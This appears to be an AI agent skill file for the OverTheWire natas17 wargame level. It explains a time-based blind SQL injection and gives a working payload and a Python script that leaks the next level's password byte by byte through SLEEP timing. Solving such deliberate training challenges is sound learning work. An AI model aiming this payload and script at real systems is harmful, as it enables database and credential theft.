---
name: natas-17
description: >-
  Use when solving OverTheWire natas17: given natas17 credentials, exploit the
  time-based blind SQL injection (no output; use IF(cond, SLEEP(n), 0) as a
  timing oracle) in the username check to leak natas18's password one byte at a
  time with ASCII(SUBSTRING(...)) binary search, and print it.
---
# natas17

Solve OverTheWire **natas17** and print **natas18's** password.

## Weakness

Same injectable query as natas16's sibling level — the POSTed `username` is
concatenated straight into:

```sql
SELECT * from users where username="<input>"
```

but here **both result branches are commented out**, so the page prints nothing
whether or not a row matches. There is no boolean oracle. However, MySQL
supports `SLEEP()`, and `AND` short-circuits left-to-right, so
`IF(<cond>, SLEEP(n), 0)` sleeps **only when `<cond>` is true**. The response
time becomes the oracle: a **time-based blind SQL injection**.

## Approach

Inject (the trailing `AND "1"="1` balances the `"` PHP appends):

```
natas18" AND IF(ASCII(SUBSTRING(password,<pos>,1)) > <n>, SLEEP(3), 0) AND "1"="1
```

- `ASCII(SUBSTRING(password,pos,1))` is the raw byte value, so comparisons are
  **case-sensitive** with no `COLLATE`/`BINARY` (both error on this DB).
- **Binary-search** each byte over the ASCII range (~7 requests/char); a code of
  0 means we're past the end of the password.
- The network path has an IPS that occasionally drops packets and adds jitter,
  so retry on timeout and take the **median of 3 timed samples** per bit with a
  wide `SLEEP(3)` gap — otherwise a single slow/fast response flips a bit.

## Run

Inputs: natas17 username and password. On this setup the natas hosts are only
reachable from the user's desktop (machine x1c), so run the script there. It
takes ~15-20 min because every true bit costs three real 3-second sleeps.

```bash
python3 solve.py <natas17_password>
```

`solve.py`:

```python
#!/usr/bin/env python3
import sys, time, statistics, urllib.request, urllib.parse, base64

PW = sys.argv[1] if len(sys.argv) > 1 else sys.exit("usage: solve.py <natas17_password>")
URL  = 'http://natas17.natas.labs.overthewire.org/index.php'
AUTH = base64.b64encode(f'natas17:{PW}'.encode()).decode()
SLEEP = 3.0          # seconds the DB sleeps when the condition is true
THRESHOLD = 1.5      # median response slower than this => SLEEP fired

def once(cond):
    username = f'natas18" AND IF({cond}, SLEEP({SLEEP}), 0) AND "1"="1'
    data = urllib.parse.urlencode({'username': username}).encode()
    for _ in range(6):                      # retry transient drops (IPS on path)
        req = urllib.request.Request(URL, data=data)
        req.add_header('Authorization', 'Basic ' + AUTH)
        try:
            t0 = time.time()
            urllib.request.urlopen(req, timeout=12).read()
            return time.time() - t0
        except Exception:
            time.sleep(1)
    raise RuntimeError(f"request kept failing for cond: {cond}")

def slept(cond):
    return statistics.median(once(cond) for _ in range(3)) > THRESHOLD

def code_gt(pos, n):
    return slept(f'ASCII(SUBSTRING(password,{pos},1)) > {n}')

assert code_gt(1, 0)   is True,  "positive control failed"
assert code_gt(1, 999) is False, "negative control failed"

def find_code(pos):
    lo, hi = 0, 127
    while lo < hi:
        mid = (lo + hi) // 2
        if code_gt(pos, mid):
            lo = mid + 1
        else:
            hi = mid
    return lo

pw = ''
pos = 1
while True:
    code = find_code(pos)
    if code == 0:
        break
    pw += chr(code)
    pos += 1
print(pw)
```

## Verify

Confirm the recovered password authenticates to natas18 (expect HTTP 200):

```bash
curl -s -o /dev/null -w "%{http_code}\n" -u "natas18:<printed_password>" \
  http://natas18.natas.labs.overthewire.org/
```
